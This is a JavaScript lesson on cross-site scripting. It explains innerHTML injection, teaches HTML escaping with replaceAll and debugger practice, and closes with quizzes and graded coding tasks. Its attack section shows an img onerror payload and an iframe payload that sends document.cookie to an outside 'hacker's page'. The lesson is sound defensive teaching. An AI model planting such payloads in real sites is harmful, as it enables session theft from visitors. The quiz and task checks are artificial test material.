# ![ico-30 study] XSS⟪XSS⟫

**XSS** (Cross-Site Scripting) is an attack in which a hacker slips their own code to a site, and the site itself puts it on the page. The code runs in the visitor’s browser — with their cookies, their session and their access.
^^Why X and not C? The abbreviation CSS is already taken by styles, and confusion is the last thing security needs.^^

In this practice we’ll take apart a simple attack, defend against it with string methods, and get some practice with the debugger along the way.

___

## ![ico-25 icon] How the attack works⟪How_the_attack_works⟫

Picture a guestbook: a visitor writes a comment, and the site shows it to everyone. To put the text on the page, the site assigns the string to the **~innerHTML~** property of a page element. This property doesn’t just show the string: the browser reads it as HTML markup and creates elements from it. We’ll talk about elements and their properties in detail in the lesson [DOM elements](DOM-elements); for now this is enough.

And now, instead of a comment, the hacker writes this:

~~~html
&lt;img src="x" onerror="document.body.innerHTML = String.fromCharCode(88, 83, 83)">
~~~

The browser sees the tag **~img~** and creates a picture. There is no picture at the address **~x~**, it fails to load — and the browser runs the code from the attribute **~onerror~** (“on error”). The code here is harmless: **~String.fromCharCode(88, 83, 83)~** is the string **~'XSS'~** (remember [String.fromCharCode()](String-fromCharCode)?), and **~document.body.innerHTML~** replaces everything on the page with that string. But any other code could be in its place.

^^Why not just **~&lt;script>~**? Because **~innerHTML~** does not run the **~script~** tags it inserts. But handler attributes like **~onerror~** or **~onmouseover~** it does run. Hackers know.^^

![](illustrations/xss-attack.svg)

A real attack doesn’t write “XSS”; it walks off with the cookies. **cookies** are small strings a site keeps in the browser, and among them there is often the user’s “pass” — the session identifier. With it, the hacker logs in to the site as you, no password needed. More in the lesson [cookie](cookie).

Here is such an attack: as soon as you hover over the frame, the page goes off to the hacker’s site, and the cookies travel right in the address.

~~~html
&lt;iframe src="js/attack.html"
  onmouseover="window.open('https://garevna.github.io/js-samples/js/attack.html#' + document.cookie, '_self')">
&lt;/iframe>
~~~

^^The training “hacker’s page” just shows what it was given. A real one would quietly save it and say nothing.^^

___

## ![ico-25 icon] Try it yourself⟪Try_it_yourself⟫

Below is a guestbook in a sandbox: the site’s page runs in a frame cut off from the lesson, so break it boldly. Post a comment as it is, then reload the page and post the same comment through **~escapeHtml~** — the function from the next section.

{{{xss-sandbox.js}}}

___

## ![ico-25 icon] Defending with string methods⟪Defending_with_string_methods⟫

### ![ico-20 icon] Spotting it: includes • toLowerCase⟪Spotting_it:_includes_•_toLowerCase⟫

The first idea is to look for a dangerous piece in the comment and not let it through. We have a way to search a string: **~includes~**.

~~~demo
> var comment = '<IMG SRC=x onerror=steal()>'
< undefined
> comment.includes('<img')
< false
> comment.toLowerCase().includes('<img')
< true
~~~

Case is no obstacle for a hacker: the browser doesn’t care whether it is **~IMG~** or **~img~**, but **~includes~** does. So first **~toLowerCase~**, then the search.

![ico-20 warn] But a filter based on a list of “bad” tags is an endless game of catch-up: today you ban **~&lt;img~**, tomorrow **~&lt;svg onload=…>~** or **~&lt;iframe~** shows up. It’s more reliable not to guess which tags are dangerous, but to stop the string from becoming markup at all. The bluntest way is to let nothing through that has the sign **~&lt;~**: without it, no tag can start. That’s what we’ll do in the first task, even though an innocent **~2 &lt; 3~** gets caught in the crossfire too.

___

### ![ico-20 icon] Defusing it: replaceAll⟪Defusing_it:_replaceAll⟫

HTML’s special characters have “codes” — **entities**. The browser draws them as ordinary characters but never starts markup with them. Replace all the dangerous characters in a comment with entities, and the string stays a string. This is called **escaping**.

![](illustrations/xss-defence.svg)

| **~&amp;~** | **~&amp;amp;~** |
| **~&lt;~** | **~&amp;lt;~** |
| **~&gt;~** | **~&amp;gt;~** |
| **~"~** | **~&amp;quot;~** |
| **~'~** | **~&amp;#39;~** |

Five replacements — five calls of **~replaceAll~** in a chain:

~~~js
function escapeHtml (text) {
  return text
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;')
    .replaceAll("'", '&#39;')
}
~~~

~~~demo
> escapeHtml('<b>Hi</b>')
< '&lt;b&gt;Hi&lt;/b&gt;'
> escapeHtml('Tom & Jerry')
< 'Tom &amp; Jerry'
~~~

![ico-20 warn] The ampersand goes first. Otherwise the engine first turns **~&lt;~** into **~&amp;lt;~**, then replaces the ampersand in that very **~&amp;lt;~** — and you get **~&amp;amp;lt;~**. That is exactly what will be written on the screen instead of the sign.

~~~demo
> '<'.replaceAll('<', '&lt;').replaceAll('&', '&amp;')
< '&amp;lt;'
~~~

Looking ahead: page elements have a property **~textContent~** — it puts a string in as text only, so there is nothing to escape ([DOM elements](DOM-elements)). And a server can mark a cookie with the flag **~HttpOnly~**, and then **~document.cookie~** simply won’t see it ([cookie](cookie)). But today our weapon is string methods.

___

## ![ico-25 icon] Practice: the debugger⟪Practice:_the_debugger⟫

Now the same attack on a real page, and we’ll watch it from the inside, through the debugger. We went over the **~Sources~** panel in the lesson [Chrome DevTools](Chrome-dev-tools).

![](illustrations/xss-debugger.svg)

1. [![ico-20 link] Open the training page](samples/03) and DevTools (**~F12~**).
2. On the **~Sources~** tab, open the file **~js/index03.js~**. The function **~testUserText~** is supposed to check the user’s text, but for now it returns it as it is.
3. Click the line number of **~return userText~** — a blue mark appears: a breakpoint.
4. Copy the first attack from this lesson, paste it into the input field on the page and press **~Enter~**. The engine reaches the breakpoint and freezes **before** that line.
5. Look at **~Scope~**: there is the value of **~userText~** — the hacker’s whole string. The tooltip shows the same if you hover over **~userText~** in the code.
6. Press **~F8~** (resume) and watch the page turn into “XSS”. Reload it.
7. On the **~Application~** → **~Cookies~** tab, see which cookies the page keeps, and change any value with a double click. Then paste the second attack, hover over the frame — and find your value on the “hacker’s page”.
8. Now the defence. Set the breakpoint again, paste the attack and, while the engine is paused, rewrite **~testUserText~** right in **~Sources~**: if the text has **~&lt;~** in it, the function should return the message **~'XSS attack repelled'~** with the current date and time. Save (**~Ctrl+S~**) and resume (**~F8~**).

^^An edit in **~Sources~** lives until the page is reloaded: the file on the server doesn’t change. You can check your function in the first task below.^^

___

## ![ico-25 hw] Tests⟪Tests⟫

♣♣♣♣
? What is XSS?

- Guessing a server’s password
= Incorrect. That’s a different attack. In XSS, nobody breaks into the server at all.

+ Someone else’s code that the site itself put on its page
= That’s right! The hacker only slips in a string; the site itself puts it on the page and runs it.

- A bug in CSS styles
= Incorrect. The X in the name is there precisely so it isn’t confused with styles.

- A virus on the user’s computer
= Incorrect. Nothing gets installed: the code lives only on the site’s page.

? What will the console print?

~~~js
console.log('<IMG SRC=x>'.includes('<img'))
~~~

- true
= Incorrect. **~includes~** is case-sensitive: **~IMG~** and **~img~** differ for it.

+ false
= That’s right! We look for **~img~** in small letters, and the string has capitals. That’s why **~toLowerCase~** comes first.

- -1
= Incorrect. **~indexOf~** would return **~-1~**. **~includes~** answers **_~true~_** or **_~false~_**.

- 0
= Incorrect. **~indexOf~** would return an index; **~includes~** answers **_~true~_** or **_~false~_**.

? Why does the attack use an **~img~** tag with **~onerror~** rather than **~&lt;script>~**?

+ **~innerHTML~** doesn’t run an inserted **~script~**, but it does run handlers
= That’s right! A **~script~** tag inserted with **~innerHTML~** just lies there, while **~onerror~** fires.

- **~onerror~** works faster
= Incorrect. Speed has nothing to do with it: a **~script~** inserted with **~innerHTML~** won’t run at all.

- The **~script~** tag is banned in all browsers
= Incorrect. It isn’t banned: every page is full of them. It just doesn’t work through **~innerHTML~**.

- An **~img~** makes the code shorter
= Incorrect. Length has nothing to do with it; it’s about what **~innerHTML~** runs and what it doesn’t.

? What will the console print?

~~~js
console.log('<b>'.replaceAll('<', '&lt;').replaceAll('&', '&amp;'))
~~~

- &amp;lt;b>
= Incorrect. That’s what the string looks like if **~&~** is replaced first. Here the order is the other way round.

+ &amp;amp;lt;b>
= That’s right! First **~<~** became **~&amp;lt;~**, then the ampersand in it became **~&amp;amp;~**. That’s why **~&~** is replaced first.

- &lt;b>
= Incorrect. It’s a string, not a browser: the console doesn’t turn entities into characters.

- &amp;amp;b>
= Incorrect. **~<~** doesn’t vanish; it is replaced whole by **~&amp;lt;~**.

? What does the browser do with **~&amp;lt;~** in a string assigned to **~innerHTML~**?

+ Draws the sign **~&lt;~** but starts no tag with it
= That’s right! That’s what entities are for: the sign is visible, but there is no markup.

- Shows the letters **~&amp;lt;~**
= Incorrect. They would stay letters with double escaping. A single entity is drawn as the sign.

- Deletes it
= Incorrect. Nothing disappears: the entity turns into the sign.

- Starts a tag with it
= Incorrect. Just the opposite: that is the whole point of escaping.

? Why is a filter based on a list of “bad” tags unreliable?

+ There will always be a tag or attribute that isn’t on the list
= That’s right! A hacker needs only one hole, while you have to foresee them all. Escaping closes them all at once.

- **~includes~** is too slow
= Incorrect. Speed has nothing to do with it; the problem is that the list is never complete.

- Browsers don’t let you check strings
= Incorrect. You can check strings as much as you like.

- A list can’t be kept in an array
= Incorrect. It can, it just will never be complete.
♣♣♣♣

___

## ![ico-25 hw] Quest⟪Quest⟫

♠♠♠♠ The function **~testUserText~** from the practice: if the text has the sign **~&lt;~** in it, it should return **~'XSS attack repelled: '~** with the current date and time, and otherwise the text itself. Right now it catches only **~&lt;script~** in small letters, and without a date.
function testUserText (userText) {
  if (userText.includes('<script')) {
    return 'XSS attack repelled'
  }
  return userText
}

console.log(testUserText('<img src="x" onerror="steal()">'))
???
? 3 | the img attack is repelled
testUserText('<img src="x" onerror="steal()">').startsWith('XSS attack repelled')

? 2 | capital letters don’t get through either
testUserText('<IFRAME SRC=x>').startsWith('XSS attack repelled')

? 2 | the message has the current date
testUserText('<b>').includes(String(new Date().getFullYear()))

? 1 | ordinary text is left alone
testUserText('Nice lesson, thanks!') === 'Nice lesson, thanks!'
♠♠♠♠

♠♠♠♠ The function **~escapeHtml~** should replace **~&~**, **~&lt;~**, **~>~**, **~"~** and **~'~** with their entities. Right now it spoils the entities it has just made and forgets the apostrophe.
function escapeHtml (text) {
  return text
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('&', '&amp;')
    .replaceAll('"', '&quot;')
}

console.log(escapeHtml('<b>Tom & Jerry</b>'))
???
? 3 | tags turn into text
escapeHtml('<b>') === '&lt;b&gt;'

? 2 | the ampersand is replaced
escapeHtml('Tom & Jerry') === 'Tom &amp; Jerry'

? 1 | double quotes are replaced
escapeHtml('"') === '&quot;'

? 2 | the apostrophe is replaced
escapeHtml("'") === '&#39;'
♠♠♠♠

♠♠♠♠ A guest’s name is shown in a greeting. The function **~safeName~** should remove the spaces at the edges, cut the name to 20 characters and replace **~&lt;~** and **~>~** with entities. Right now the spaces stay, **~>~** is not replaced, and cutting after replacing can slice an entity in half.
function safeName (name) {
  return name.replaceAll('<', '&lt;').slice(0, 20)
}

console.log('Hi, ' + safeName('  <b>Ann</b>  ') + '!')
???
? 2 | the spaces at the edges are gone
safeName('  Ann  ') === 'Ann'

? 3 | both tag signs are replaced
safeName('<b>') === '&lt;b&gt;'

? 3 | no entity is sliced
safeName('aaaaaaaaaaaaaaaaaaa<') === 'aaaaaaaaaaaaaaaaaaa&lt;'
♠♠♠♠

___

[![ico-20 link] XSS](https://owasp.org/www-community/attacks/xss/)
[![ico-20 link] websitesecurity](https://www.acunetix.com/websitesecurity/cross-site-scripting/)
